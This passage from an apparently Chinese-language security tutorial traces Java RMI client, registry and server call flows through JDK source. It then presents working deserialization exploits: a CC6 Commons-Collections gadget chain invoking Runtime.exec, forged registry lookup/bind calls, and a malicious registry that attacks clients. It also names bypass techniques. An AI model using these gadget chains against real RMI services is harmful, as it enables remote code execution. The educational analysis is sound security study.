然后检查调用的方法是否是一个object类的方法，是的话则调用`invokeObjectMethod(proxy, method, args);`进行处理，如果不是检查被调用的方法是否是 `finalize` 方法，并且不允许调用 `finalize`。如果是，返回 `null` 表示忽略此调用。不是则调用`invokeRemoteMethod(proxy, method, args);`进行处理

我们这里是调用了`invokeRemoteMethod(proxy, method, args);`方法

![image-20240118163945978](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240118163945978.png)

跟进到这个方法我们可以看到是调用了ref的invoke方法。

继续跟进

![image-20240118164219131](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240118164219131.png)

这里通过`ref.getChannel().newConnection();`新建了一个连接对象

![image-20240118191816146](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240118191816146.png)

这里使用循环遍历方法的参数类型数组，对每个参数进行序列化并写入输出流中。

![image-20240118192527476](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240118192527476.png)

`marshalValue`是一个用于序列化给定类型的值到输出流的自定义方法。这是为了将方法参数转换为字节流，以便在远程调用中传递。我们跟进到这个方法里面可以看到，这个方法是根据类型的不同采用不同的序列化策略。而这个值就是我们调用方法时传入的参数的值。

![image-20240118192842910](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240118192842910.png)

对传入的参数进行序列化后，可与看到这里又调用了`executeCall()`方法，分析到这里我们可以发现只要是客户端的请求都会调用这个方法进行网络通信。

![image-20240118193147064](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240118193147064.png)

这里从 `StreamRemoteCall` 对象 `call` 中获取输入流，用于读取从远程方法调用返回的数据。反序列化的实现是在这个`unmarshalValue`这个自定义方法中实现的。

![image-20240118193336272](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240118193336272.png)

同样是根据值的类型实行不同的反序列化策略

![image-20240118193453624](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240118193453624.png)

根据调试信息是可以看到这里是通过反序列化读取到了返回信息。

### 5、客户端请求注册中心-注册中心

我们上面分析了客户端请求注册中心的时候在客户端部分的调用流程，我们这里分析当注册中心收到客户端的请求后，注册中心的调用流程：

我们前面在分析创建注册中心的流程时，创建注册中心的时候在服务端开启了一个监听。

![image-20240119161915355](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119161915355.png)

跟进到这个listen方法·

![image-20240119162048633](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119162048633.png)

在listen方法里面我们可以看到是开启了一个新线程，用于接受远程调用。然后对这个接受的远程调用就在这个新线程里面进行了处理，跟进到这个处理线程里面。

![image-20240119162241140](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119162241140.png)

在这个线程的run方法里面写了一个处理的`executeAcceptLoop()`方法

```iseeu
private void executeAcceptLoop() {
    if (tcpLog.isLoggable(Log.BRIEF)) {
        tcpLog.log(Log.BRIEF, "listening on port " +
                   getEndpoint().getPort());
    }

    while (true) {
        Socket socket = null;
        try {
            socket = serverSocket.accept();

            /*
             * Find client host name (or "0.0.0.0" if unknown)
             */
            InetAddress clientAddr = socket.getInetAddress();
            String clientHost = (clientAddr != null
                                 ? clientAddr.getHostAddress()
                                 : "0.0.0.0");

            /*
             * Execute connection handler in the thread pool,
             * which uses non-system threads.
             */
            try {
                connectionThreadPool.execute(
                    new ConnectionHandler(socket, clientHost));
            } catch (RejectedExecutionException e) {
                closeSocket(socket);
                tcpLog.log(Log.BRIEF,
                           "rejected connection from " + clientHost);
            }

        }
```

这个方法首先就是接受了客户端的请求，然后获取了客户端的ip地址

但是这里可以看到，接受请求后，又创建了一个线程`new ConnectionHandler(socket, clientHost)`

这里也就是接受到客户端请求后，将这个请求交给这个线程处理

![image-20240119162858471](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119162858471.png)

跟进这个线程，继续分析这个线程的run方法，在这个方法里面首先就是设置了线程的名称，以及执行run0方法然后再run0方法被执行后还原这个线程的名称。继续跟进到这个run0方法。

```iseeu
byte protocol = in.readByte();
switch (protocol) {
case TransportConstants.SingleOpProtocol:
    // no ack for protocol

    // create dummy channel for receiving messages
    ep = new TCPEndpoint(remoteHost, socket.getLocalPort(),
                         endpoint.getClientSocketFactory(),
                         endpoint.getServerSocketFactory());
    ch = new TCPChannel(TCPTransport.this, ep);
    conn = new TCPConnection(ch, socket, bufIn, bufOut);

    // read input messages
    handleMessages(conn, false);
    break;

case TransportConstants.StreamProtocol:
    // send ack
    out.writeByte(TransportConstants.ProtocolAck);

    // suggest endpoint (in case client doesn't know host name)
    if (tcpLog.isLoggable(Log.VERBOSE)) {
        tcpLog.log(Log.VERBOSE, "(port " + port +
            ") " + "suggesting " + remoteHost + ":" +
            remotePort);
    }

    out.writeUTF(remoteHost);
    out.writeInt(remotePort);
    out.flush();

    // read and discard (possibly bogus) endpoint
    // REMIND: would be faster to read 2 bytes then skip N+4
    String clientHost = in.readUTF();
    int    clientPort = in.readInt();
    if (tcpLog.isLoggable(Log.VERBOSE)) {
        tcpLog.log(Log.VERBOSE, "(port " + port +
            ") client using " + clientHost + ":" + clientPort);
    }

    // create dummy channel for receiving messages
    // (why not use clientHost and clientPort?)
    ep = new TCPEndpoint(remoteHost, socket.getLocalPort(),
                         endpoint.getClientSocketFactory(),
                         endpoint.getServerSocketFactory());
    ch = new TCPChannel(TCPTransport.this, ep);
    conn = new TCPConnection(ch, socket, bufIn, bufOut);

    // read input messages
    handleMessages(conn, true);
    break;

case TransportConstants.MultiplexProtocol:
    if (tcpLog.isLoggable(Log.VERBOSE)) {
        tcpLog.log(Log.VERBOSE, "(port " + port +
            ") accepting multiplex protocol");
    }

    // send ack
    out.writeByte(TransportConstants.ProtocolAck);

    // suggest endpoint (in case client doesn't already have one)
    if (tcpLog.isLoggable(Log.VERBOSE)) {
        tcpLog.log(Log.VERBOSE, "(port " + port +
            ") suggesting " + remoteHost + ":" + remotePort);
    }

    out.writeUTF(remoteHost);
    out.writeInt(remotePort);
    out.flush();

    // read endpoint client has decided to use
    ep = new TCPEndpoint(in.readUTF(), in.readInt(),
                         endpoint.getClientSocketFactory(),
                         endpoint.getServerSocketFactory());
    if (tcpLog.isLoggable(Log.VERBOSE)) {
        tcpLog.log(Log.VERBOSE, "(port " +
            port + ") client using " +
            ep.getHost() + ":" + ep.getPort());
    }

    ConnectionMultiplexer multiplexer;
    synchronized (channelTable) {
        // create or find channel for this endpoint
        ch = getChannel(ep);
        multiplexer =
            new ConnectionMultiplexer(ch, bufIn, sockOut,
                                      false);
        ch.useMultiplexer(multiplexer);
    }
    multiplexer.run();
    break;

default:
    // protocol not understood, send nack and close socket
    out.writeByte(TransportConstants.ProtocolNack);
    out.flush();
    break;
}
```

run0前半部分是基于 Java RMI 的服务端处理逻辑，用于接受来自客户端的请求，并在接收到请求后进行一系列的处理，包括检测是否有 HTTP 封装、验证协议头等。我们主要看这后半部分，后半部分通过一个switch用于根据读取到的协议类型（`protocol`）来执行不同的处理逻辑，主要涉及到 SingleOpProtocol、StreamProtocol 和 MultiplexProtocol 这三种协议。

根据前面客户端请求注册中心的分析，可以知道，客户端是通过序列化进行传输的，那么这里就会触发这个StreamProtocol 逻辑调用`handleMessages()`进行处理。

![image-20240119164828359](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119164828359.png)

再`handleMessages()`会从输入流中读出操作码，然后根据操作码执行不同的逻辑。

![image-20240119164909214](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119164909214.png)

这段代码主要写了三种类型的处理逻辑：RMI调用，ping请求和DGC 确认。我们这里是RMI调用这里就会调用`TransportConstants.Call`:处理逻辑进行处理。

![image-20240119165220775](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119165220775.png)

RMI的调用处理逻辑里面还是调用这个serviCall方法进行处理

![image-20240119165622118](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119165622118.png)

在这个serviceCall方法里面，从 ObjectTable 中获取封装的 Target 对象

这个Target和OBjectable我们应该很熟悉了，我们在服务端创建远程服务或者注册中心的时候最终都会将封装的Target放入到这个objectTable里面。

![image-20240119170241251](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119170241251.png)

![image-20240119170323910](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240119170323910.png)

这里从 ObjectTable 中获取封装的 Target 对象，并获取其中的封装的 UnicastServerRef 以及 RegistryImpl 对象。然后调用 UnicastServerRef 的 `dispatch` 方法。

![image-20240121134021804](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121134021804.png)

然后继续跟进

![image-20240121134149828](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121134149828.png)

然后会判断skel师是否为空我们这里根据变量调试信息可以看到这里的skel并不为空，用来区分注册中心和服务端

然后我们这里是不为空的就会调用这个oldDispatch方法

![image-20240121134934298](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121134934298.png)

![image-20240121135155865](C:/Users/guoju/AppData/Roaming/Typora/typora-user-images/image-20240121135155865.png)

在oldDispatch方法中首先是通过 `skel` 对象的 `getOperations` 方法获取与该骨架对象关联的操作数组。然后可以看的调用`unmarshalCustomCallData`方法对从输入流获取的数据进行反序列化，然后调用skel的dispatch方法，那么这里也就是`RegistryImpl_Skel`的dispatch方法

![image-20240121142149000](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121142149000.png)

RegistryImpl_Skel 的 `dispatch` 方法根据流中写入的不同的操作类型分发给不同的方法处理，例如 0 代表着 bind 方法，则从流中读取对应的内容，反序列化，然后调用 RegistryImpl 的 bind 方法进行绑定。

客户端请求注册中心调用的是lookup这里也就是：

```iseeu
case 2: // lookup(String)
{
    java.lang.String $param_String_1;
    try {
        ObjectInputStream in = (ObjectInputStream)call.getInputStream();
        $param_String_1 =
                SharedSecrets.getJavaObjectInputStreamReadString().readString(in);
    } catch (ClassCastException | IOException e) {
        call.discardPendingRefs();
        throw new java.rmi.UnmarshalException("error unmarshalling arguments", e);
    } finally {
        call.releaseInputStream();
    }
    java.rmi.Remote $result = server.lookup($param_String_1);
    try {
        java.io.ObjectOutput out = call.getResultStream(true);
        out.writeObject($result);
    } catch (java.io.IOException e) {
        throw new java.rmi.MarshalException("error marshalling return", e);
    }
    break;
}
```

`$param_String_1 =SharedSecrets.getJavaObjectInputStreamReadString().readString(in);`这里就是对获取到的方法名序列化后的值进行反序列化，然后再调用lookup方法进行查询，然后将查询的结果进行序列化。这也就是说为什么客户端要对响应结果进行反序列化。

### 6、客户端请求服务端-服务端

![image-20240121150510136](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121150510136.png)

客户端请求服务端服务端的工作流程的和注册中心的前半部分是一样的。

![image-20240121150707557](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121150707557.png)

不同的是在调用unicastServerRef的dispatch方法处，再dispatch方法中会进行一个判断判断skel是否为空，也就是判断当前是注册端还是服务端调用，上面我们再分析注册端地调用流程的时候，这里的skel是存在的所有调用了olddispatch方法，但是当服务端调用的时候这里的skel是为空的，所以这里并不会调用oldDispatch方法，而是继续向下调用，这就是在调用注册端和服务端流程不同的地方：

![image-20240121151758603](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121151758603.png)

这里首先就是获取到我们传入的参数也就是我们要调用的方法名

![image-20240121152200407](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121152200407.png)

我们在客户端传入的数据是进行了序列化的，所以在服务端在处理的时候要进行反序列化

![image-20240121152307670](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121152307670.png)

然后根据传入的类型调用不同的反序列逻辑

![image-20240121152422950](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121152422950.png)

![image-20240121152600743](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121152600743.png)

然后在这里调用invoke方法进行远程调用

![image-20240121152647454](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121152647454.png)

根据参数调试信息我们可以看到调用结果就是hellorun…

![image-20240121152736760](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121152736760.png)

然后后面就是对调用结果进行序列化

![image-20240121152801957](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121152801957.png)

同样是根据类型调用不同的序列化策略，服务将远程调用结果通过序列化传给客户端，客户端收到后在进行反序列化就可以获取到远程调用的值，然后在进行后续处理。

## 五、RMI攻击

通过前面分析RMI注册端，客户端和服务端的调用流程，可以发现客户端在进行调用注册中心或者服务端的时候是通过序列化和反序列化进行数据传输的，那么我们这里可以对序列化或者反序列化的数据进行控制或者修改就能对相应的服务进行攻击。

### 1、攻击server端

**（1）恶意服务参数**

我们前面分析到当客户端请求注册中心获取到stub后，会调用这个stub与服务端进行请求，stub会将客户端传递的参数进行序列化然后传给服务端，服务端会对收到的客户端参数进行反序列化，然后进行调用，如果这个参数是 Object 类型的情况下，Client 端可以传给 Server 端任意的类，这个时候就会造成一个反序列化漏洞，攻击者可以构造恶意的攻击类传递过去，对服务端进行攻击和利用。

客户端对传递的参数进行序列化：

![image-20240121163016162](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121163016162.png)

服务端对获取到的参数进行反序列化：

![image-20240121163052185](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121163052185.png)

新建一个传递object类型的方法

![image-20240121163218341](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121163218341.png)

然后修改客户端代码，调用saygoodbye，传递构造的恶意代码：

```iseeu
package RMIfenxi;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.lang.reflect.*;
import java.rmi.NotBoundException;
import java.rmi.RemoteException;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

public class Client {
    public static void main(String[] args) throws RemoteException, NotBoundException, ClassNotFoundException, InvocationTargetException, InstantiationException, IllegalAccessException, NoSuchMethodException, NoSuchFieldException {

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null}),
                new InvokerTransformer("invoke",new Class[]{Object.class, Object[].class}, new Object[]{null, null}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{new String("calc")})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        HashMap<Object, Object> map = new HashMap<>();
        Map<Object, Object> lazyMap = LazyMap.decorate(map, new ConstantTransformer(1));
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "ceshi");
        HashSet hashSet=new HashSet();
        hashSet.add(tiedMapEntry);
        lazyMap.remove("test1");
        lazyMap.remove("ceshi");
        Class c = LazyMap.class;
        Field factory = c.getDeclaredField("factory");
        factory.setAccessible(true);
        factory.set(lazyMap,chainedTransformer);

        Registry registry = LocateRegistry.getRegistry("192.168.1.15", 1099);//获取远程主机对象
        rmi hello = (RMIfenxi.rmi) registry.lookup("saygoodbye");

        hello.saygoodbye(hashSet);
}
}
```

这里构造的恶意代码为CC6的利用代码

然后正常启动服务端

![image-20240121163526074](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121163526074.png)

服务端启动后，启动客户端进行远程方法的调用

![image-20240121163604935](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240121163604935.png)

可以看到，当客户端进行远程调用后就会执行我们的命令，调用计算器程序，当服务端收到我们传递的恶意代码参数，就会对其进行反序列化，然后就会触发CC6利用链，然后执行弹出计算器的命令。

但是有一点要注意的是传入的参数不能是基本类型，

![image-20240123155452630](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240123155452630.png)

我们可以看到在其反序列化的逻辑中如果是string，int等基础类型就会进入其相应的处理逻辑中，那么我们就不能够反序列化利用成功了，当传入参数的类型不是基础类型的时候才会进入else子句中调用readObject中进行反序列化处理。

那这里如果我们传入的不是基础类型外的非Object类型，是否能够反序列化成功。

一般情况下通常客户端和服务端的调用的服务接口是一样的，那么如果我们修改服务端的接口类型为为其他类型，但是客户端仍然定义接受Object类型，是否还能触发反序列化漏洞呢？

答案是不能的，在调用的过程中会抛出异常

![image-20240123191055104](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240123191055104.png)

这是因为在服务端没有找到相应的调用方法，是在 UnicastServerRef 的 `dispatch` 方法中在 `this.hashToMethod_Map` 中通过 Method 的 hash 来查找的。这个 hash 实际上是一个基于方法签名的 SHA1 hash 值。这里找到的是服务端我们设置的类型的hash值，但是我们传递的是object类的数据，所以导致抛出异常，这里有几种解决方法，也就是绕过手法：

- 通过网络代理，在流量层修改数据
- 自定义 “java.rmi” 包的代码，自行实现
- 字节码修改
- 使用 debugger

详情可以参考下面几篇文章：

<https://su18.org/post/rmi-attack/#1-%E6%81%B6%E6%84%8F%E6%9C%8D%E5%8A%A1%E5%8F%82%E6%95%B0>

[https://xz.aliyun.com/t/7930?time__1311=n4%2BxnD0G0%3DeQqiIPAKDsA3OhIDCSDgnrQrnhYD&alichlgref=https%3A%2F%2Fxz.aliyun.com%2Ft%2F7930#toc-6](https://xz.aliyun.com/t/7930?time__1311=n4+xnD0G0=eQqiIPAKDsA3OhIDCSDgnrQrnhYD&alichlgref=https://xz.aliyun.com/t/7930#toc-6)

**（2）远程加载对象**

利用条件毕竟苛刻

可以参考下面文章：

<https://paper.seebug.org/1091/#serverrmi-server>

<https://su18.org/post/rmi-attack/#2-%E5%8A%A8%E6%80%81%E7%B1%BB%E5%8A%A0%E8%BD%BD>

### 2. 攻击 Registry 端

客户端请求注册中心客户端序列化：

![image-20240123192950465](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240123192950465.png)

客户端请求注册中心注册中心反序列化：

![image-20240123193046171](https://jublog.oss-cn-beijing.aliyuncs.com/image/image-20240123193046171.png)

客户端向注册中心发起请求的时候是通过序列化进行数据传输的，我们可以看到客户端将传入的参数进行序列化，然后调用invoke方法传递给注册中心，所以后面的代码对攻击没有什么影响，但是，这里这个功能只接受一个字符串作为参数，那么skel在进行反序列化的时候也只会对字符串进行反序列化，这样的话我们的恶意类是不是就无法利用的。但是这里实际上客户端已经获取到了RegistryImpl_Stub了，也就是获取到了里面的ref，我们这里可以自己定义通信的对象，我们可以直接在本地写一个lookeup方法然后把恶意对象发给注册中心就能够实现反序列化利用了。

同样的这里服务端和客户端也是一样的道理，只不过服务端使用的是bind方法，那我们直接重写一个bind的方法，然后将恶意对象发给注册中心就能够实现利用：

```iseeu
public class RegistryExploit {
    public static void main(String[] args) throws Exception{
        RegistryImpl_Stub registry = (RegistryImpl_Stub) LocateRegistry.getRegistry("127.0.0.1", 1099);

        lookup(registry);
//        bind(registry);
    }

    public static void lookup(RegistryImpl_Stub registry) throws Exception {

            Class RemoteObjectClass = registry.getClass().getSuperclass().getSuperclass();
            Field refField = RemoteObjectClass.getDeclaredField("ref");
            refField.setAccessible(true);
            UnicastRef ref = (UnicastRef) refField.get(registry);

            Operation[] operations = new Operation[]{new Operation("void bind(java.lang.String, java.rmi.Remote)"), new Operation("java.lang.String list()[]"), new Operation("java.rmi.Remote lookup(java.lang.String)"), new Operation("void rebind(java.lang.String, java.rmi.Remote)"), new Operation("void unbind(java.lang.String)")};

            RemoteCall var2 = ref.newCall(registry, operations, 2, 4905912898345647071L);

            ObjectOutput var3 = var2.getOutputStream();

            var3.writeObject(genEvilMap());
            ref.invoke(var2);

    }

    public static void bind(RegistryImpl_Stub registry) throws Exception {

        Class RemoteObjectClass = registry.getClass().getSuperclass().getSuperclass();
        Field refField = RemoteObjectClass.getDeclaredField("ref");
        refField.setAccessible(true);
        UnicastRef ref = (UnicastRef) refField.get(registry);

        Operation[] operations = new Operation[]{new Operation("void bind(java.lang.String, java.rmi.Remote)"), new Operation("java.lang.String list()[]"), new Operation("java.rmi.Remote lookup(java.lang.String)"), new Operation("void rebind(java.lang.String, java.rmi.Remote)"), new Operation("void unbind(java.lang.String)")};

        RemoteCall var3 = ref.newCall(registry, operations, 0, 4905912898345647071L);

        ObjectOutput var4 = var3.getOutputStream();
        var4.writeObject("test");
        var4.writeObject(genEvilMap());

        ref.invoke(var3);

    }

    public static HashMap genEvilMap() throws Exception{

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime", null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null, null}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        HashMap<Object, Object> map = new HashMap<>();
        Map<Object,Object> lazyMap = LazyMap.decorate(map,new ConstantTransformer(1));

        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "aaa");

        HashMap<Object, Object> map2 = new HashMap<>();
        map2.put(tiedMapEntry, "bbb");
        lazyMap.remove("aaa");

        Class c = LazyMap.class;
        Field factoryField = c.getDeclaredField("factory");
        factoryField.setAccessible(true);
        factoryField.set(lazyMap,chainedTransformer);

        return map2;
    }
}
```

### 3、注册中心攻击客户端

通过前面的分析我们可以知道，注册中心也可以攻击客户端，客户端向注册发起请求后，注册中心同样是进行序列化然后传输给客户端，客户端会对相应的结果进行反序列化，也就是反序列化查询到的Stub对象,那么在注册中心绑定恶意对象。客户端在调用lookup方法进行反序列化的时候就会被攻击：

攻击代码：

```iseeu
public class EvilRegistry {
    public static void main(String[] args) throws Exception {
        new RemoteObjImpl();
        Remote remoteObj = new RemoteWrapper();
        Registry r = LocateRegistry.createRegistry(1099);
        r.bind("remoteObj",remoteObj);
    }
}

class RemoteWrapper implements Remote, Serializable {
    private Map map;

    RemoteWrapper() throws Exception {
        this.map = genEvilMap();//恶意代码类
    }
}
```

### 4、服务端攻击客户端

其实根据前面的分析我们就可以知道这个攻击都是相互的，客户端可以攻击服务端，服务端那么也可以反过来攻击客户端，因为客户端和服务端的传输是通过序列化和反序列化来实现，，当服务端处理客户端发过来的请求后，会通过序列化将处理的结果返回给客户端，客户端收到响应后会对其进行反序列化，那么这里服务端伪造一个恶意对象给客户端，客户端对其进行反序列化的时候就会受到攻击。

但是这里和客户端一样，这里如果返回值时Object就可以直接打，但是如果是其他类型就需要重新实现一个服务端。

这里不在详细分析了。

### 5、攻击DGC

### 6、JEP290

### 7、JEP290的绕过
